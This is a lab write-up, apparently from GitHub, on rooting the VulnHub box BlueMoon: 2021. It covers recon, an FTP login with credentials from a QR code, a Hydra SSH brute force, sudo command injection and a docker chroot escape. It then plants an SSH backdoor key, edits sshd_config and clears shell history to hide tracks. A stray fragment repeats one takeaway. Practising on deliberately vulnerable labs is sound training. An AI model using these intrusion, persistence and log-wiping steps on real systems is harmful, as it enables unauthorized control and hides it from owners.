# BlueMoon: 2021 : VulnHub Walkthrough

A little while back I decided to pop the **BlueMoon: 2021** box from VulnHub as a way to practice the whole chain such as recon, web enumeration, cred hunting, and privilege escalation. Here are how it went, step by step, with screenshots from my own run.

**Box:** BlueMoon: 2021
**Source:** [VulnHub](http://www.vulnhub.com/entry/bluemoon-2021,679/)
**Goal:** Go from zero access to root, grabbing three flags along the way
**Lab setup:** Kali Linux + BlueMoon, both VirtualBox VMs on the same host-only network

---
## 1. RUN BLUEMOON 
<img width="641" height="503" alt="image" src="https://github.com/user-attachments/assets/6064344b-8ca5-439e-9661-52e6b62f5179" />

## 2. RUN ifconfig 
once the ifconfig run we can see the attacker ip address on eth1
<img width="506" height="446" alt="Screenshot 2026-12-06 182437" src="https://github.com/user-attachments/assets/cc3ea020-20be-4f19-8734-39751e3b5be9" />

## 3. Finding the box on the network

next, i did was figure out what IP from that BlueMoon had grabbed on my host-only network.

```bash
sudo arp-scan --interface=eth1 --localnet
```

This sweeps the local subnet and lists every live host with its MAC address. Alongside my VirtualBox host and another lab VM, a new host showed up as '192.168.56.104'. That MAC prefix ('08:00:27') is VirtualBox own vendor ID, so I knew it was a VM on this network and by the given timing, it had to be BlueMoon.

![arp-scan discovering the target](screenshots/01-arp-scan-discover-target.png)

## 4. Scanning it

With an IP in hand, next was a proper service scan:

```bash
nmap -sC -sV -Pn -w -n 192.168.56.104
```

(I used `-n` to skip DNS resolution and nmap resolver was throwing an unrelated crash on my setup, so this sidestepped it entirely.)

Three ports came back:
- **21** — FTP (vsftpd 3.0.3)
- **22** — SSH (OpenSSH 7.9p1)
- **80** — HTTP (Apache 2.4.38, page titled "BlueMoon:2021")

<img width="558" height="292" alt="image" src="https://github.com/user-attachments/assets/b1a906ae-6de6-416e-9d84-db96b31fe366" />

## 5. Poking at the website

I opened the site in Firefox and checked the page source and `robots.txt` turns out, nothing useful turned up either place. so, time to brute-force for hidden directories:
<img width="762" height="666" alt="image" src="https://github.com/user-attachments/assets/b5a9ad53-ebfe-4b75-b7b6-72d35ac1d94e" />

```bash
gobuster dir -u http://192.168.56.104 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

This came back with a hidden directory called 'hidden_text', returning a 200.

![gobuster finding hidden_text](screenshots/03-gobuster-directory-brute-force.png)

## 6. The "maintenance" page

Visiting '/hidden_text' showed a plain "Under Maintenance" message with a "Thank You ..." link tucked at the bottom. That link led to a hidden QR code image on the server.

![hidden_text maintenance page](screenshots/04-hidden-text-maintenance-page.png)
<img width="766" height="595" alt="image" src="https://github.com/user-attachments/assets/da2a73b2-43a3-42ec-9499-d85997403231" />

## 7. Decoding the QR code

I saved the image and decoded it with `zbarimg` (after sorting out an internet connectivity in my Kali VM).

```bash
sudo apt-get install zbar-tools
```

<img width="568" height="505" alt="image" src="https://github.com/user-attachments/assets/e9287b11-a2a6-40f5-8f1f-e96540ac1e39" />


```bash
zbarimg ~/Downloads/QR_C0d3.png

The QR code turned out to be a little shell script rather than plain text:

#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftpp@ssword
ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

Which handed me FTP credentials straight up: 'userftp' / 'ftpp@ssword'.

![decoded QR code](screenshots/07-qr-code-decoded-ftp-creds.png)

My first FTP attempt was with the wrong username by guessing and not reading the text carefuly, which predictably got rejected:

![failed ftp login attempt](screenshots/06-ftp-login-failed-attempt.png)

## 8. Into FTP for real

```bash
ftp 192.168.56.104
```

With the real creds, I was in, and 'ls -la' showed two files waiting:

![ftp login success, file listing](screenshots/08-ftp-login-success-file-listing.png)

```bash
get information.txt
get p_lists.txt
```
<img width="556" height="194" alt="image" src="https://github.com/user-attachments/assets/960e5a76-fd38-4373-9a62-374469d769fd" />


- **information.txt** was a message addressed to "robin" hinting that's the SSH username to target.
- **p_lists.txt** was a list of candidate passwords.

![information.txt and p_lists.txt contents](screenshots/09-information-and-passwords-files.png)

I downloaded and read both files with cat. information.txt dropped a hint pointing to "robin" as the SSH username to try next, while p_lists.txt gave a small custom password list for that account, way more targeted than just throwing rockyou.txt at it. With a username and a short, realistic wordlist in hand, this set me up perfectly for the Hydra brute-force in the next step.

## 9. Cracking SSH with Hydra

With a username and a short password list in hand, this was a job for Hydra:

```bash
hydra -l robin -P p_lists.txt ssh://192.168.56.104
```

It found a match almost immediately: 'robin' / 'k4rv3ndh4nh4ck3r'.

![hydra cracking the ssh password](screenshots/10-hydra-ssh-password-cracked.png)

## 10. Shell access and flag #1

```bash
ssh robin@192.168.56.104
```

![logged in as robin over ssh](screenshots/11-ssh-login-as-robin.png)

Sitting right in the home directory was 'user1.txt':

```bash
cat user1.txt
```

**Flag 1:** 'Fl4g{u5er1r34ch3d5ucc355fully}'

<img width="383" height="74" alt="image" src="https://github.com/user-attachments/assets/1de16fbf-3b65-4661-8ff9-195c70db03a2" />


## 11. Escalating to jerry

Robin's home directory had a 'project' folder containing 'feedback.sh'. Checking 'sudo -l' revealed robin could run that script as another user, **jerry**, without a password:

```bash
sudo -l
```
```
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```
<img width="498" height="35" alt="image" src="https://github.com/user-attachments/assets/5f7bf75f-dbe5-4599-9137-b79d2fb990a6" />

Reading the script explained why that's dangerous because it takes freeform "feedback" input and executes it directly as a shell command, no sanitization at all:

```bash
sudo -u jerry /home/robin/project/feedback.sh
"Enter You FeedBack About This Target Machine : " 
```
<img width="458" height="106" alt="image" src="https://github.com/user-attachments/assets/2f068b13-d135-4111-ba33-4e802bbfa0bb" />

it will come out enter your name and enter your feedback, once you enter it type whoami to prove that you are jerry

## 12. Root, by way of Docker
after that, type id to make sure that jerry is in docker
then type

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```
This mounts the host's entire '/' into the container, then chroots into that mount by meaning commands run "inside" the container are actually operating on the real host filesystem, with container root mapping straight to host root.

`whoami` confirmed it: **root**. From there, '/root/root.txt' held the last flag.

```bash
cat /root/root.txt
```
<img width="486" height="402" alt="image" src="https://github.com/user-attachments/assets/17de5899-cee1-465c-8d80-f735157166f4" />

get the second flag = Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}

## 13. Maintaining access
With root access through the docker/chroot escape, I wanted to set up a way back in that didn't rely on repeating the whole chain every time.

mkdir -p /mnt/root/.ssh
Since I was chrooted into /mnt, this is really just creating the real .ssh folder on BlueMoon's actual root account.
<img width="262" height="33" alt="Screenshot 2026-12-06 192831" src="https://github.com/user-attachments/assets/a14d3b97-7f1d-4962-9993-d6115d611008" />

On my Kali box (separate terminal), I generated a fresh key pair:

ssh-keygen -t rsa -b 2048 -f ~/backdoor_key -N ""
cat ~/backdoor_key.pub
<img width="567" height="412" alt="Screenshot 2026-12-06 192852" src="https://github.com/user-attachments/assets/0f254d61-e1e4-4792-a141-cea899583750" />

Then back in the chroot shell, I appended that public key to root's authorized_keys and locked down the permissions, since SSH is picky about that:

echo "ssh-rsa AAAA... najihah@kali" >> /mnt/root/.ssh/authorized_keys
chmod 700 /mnt/root/.ssh
chmod 600 /mnt/root/.ssh/authorized_keys
<img width="553" height="197" alt="Screenshot 2026-12-06 193118" src="https://github.com/user-attachments/assets/0ea90fdd-1453-4392-9971-300c15bd943a" />
<img width="472" height="138" alt="Screenshot 2026-12-06 194959" src="https://github.com/user-attachments/assets/2cf14545-fe6f-4a6c-84b8-5c0a466275e6" />


Testing it from Kali, though, I still got prompted for a password instead of logging straight in:

ssh -i ~/backdoor_key root@192.168.56.104
Digging into why, I checked the SSH daemon's config:
<img width="537" height="81" alt="image" src="https://github.com/user-attachments/assets/b1a18034-ef4b-4c01-90f1-6b117fa12502" />

cat /etc/ssh/sshd_config | grep -i permitrootlogin
#PermitRootLogin prohibit-password
That line was commented out, meaning the server was falling back to its own default rather than explicitly allowing root key-based login. I tried uncommenting/overriding it:

echo "PermitRootLogin yes" >> /etc/ssh/sshd_config
service ssh restart
Failed to connect to bus: No data available
The restart failed because I was still inside the alpine chroot there's no running init system or dbus in there, since the actual sshd process lives on the real host, outside the container's namespace. So while the key itself was correctly placed, I couldn't get the live SSH daemon to pick up the config change from inside the chroot.

<img width="371" height="173" alt="Screenshot 2026-12-06 195014" src="https://github.com/user-attachments/assets/349ec81b-0b02-40c7-9bcc-28a3c61e37bf" />

## 14. Clearing tracks
Last step was trying to tidy up evidence of the session. I ran this straight from the root shell I was still in (the alpine chroot):

history
history -c && history -w
history: not found
Turns out the chroot's shell is just busybox sh, not bash there's no history command available there at all, so nothing to clear in the first place.

I exited back out to jerry's shell to try again somewhere that actually keeps history:

exit
whoami
jerry
history
history -c && history -w
cat /dev/null > ~/.bash_history
history
The output came back empty even before clearing anything, so there wasn't much of a trail to begin with on this account either possibly because history wasn't being persisted for this session.

<img width="247" height="118" alt="Screenshot 2026-12-06 195248" src="https://github.com/user-attachments/assets/99762641-b3d9-4642-b08f-e2ff2a40eb2f" />


ot on the host. It should be treated with the same care as sudo access, not handed out casually.
- QR codes, steganography, and other "hidden in plain sight" tricks are common in CTF-style boxes like this always worth checking what a stray link or image actually points to.

---
## Summary

> ### Recon
> **Technique:** `arp-scan`, `nmap`
> **Result:** Found host, open ports 21/22/80

> ### Web Enumeration
> **Technique:** `gobuster`
> **Result:** Found hidden `/hidden_text` directory

> ### Credential Hunting
> **Technique:** QR code decode (`zbarimg`)
> **Result:** FTP creds - `userftp` / `ftpp@ssword`

> ### FTP Loot
> **Technique:** `ftp`
> **Result:** Username hint ("robin") + custom password list

> ### Brute Force
> **Technique:** `hydra`
> **Result:** SSH creds - `robin` / `k4rv3ndh4nh4ck3r`

> ### User Flag
> **Technique:** SSH login
> **Result:** `Fl4g{u5er1r34ch3d5ucc355fully}`

> ### Privilege Escalation #1
> **Technique:** Sudo misconfig - `feedback.sh` command injection
> **Result:** Shell as `jerry`

> ### Privilege Escalation #2
> **Technique:** Docker group → filesystem mount + chroot
> **Result:** Root shell

> ### Root Flag
> **Technique:** `/root/root.txt`
> **Result:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`

> ### Maintain Access
> **Technique:** SSH key added via chroot
> **Result:** Key placed, but blocked by sshd config + chroot's lack of service control

> ### Clear Tracks
> **Technique:** `history -c` attempted across shells
> **Result:** No meaningful history found to clear

---

## Takeaways

- Scripts that `eval`/execute raw user input (even indirectly, like `$feedback`) are a command injection waiting to happen always a red flag in a sudoers entry.

- Being in the `docker` group is effectively equivalent to root on the host. It should be treated with the same care as sudo access, not handed out casually.

- QR codes, steganography, and other "hidden in plain sight" tricks are common in CTF-style boxes like this always worth checking what a stray link or image actually points to.

- Container-based root access doesn't always mean full control over the host's running services  namespace isolation can block things like SSH daemon reloads even with filesystem-level root.
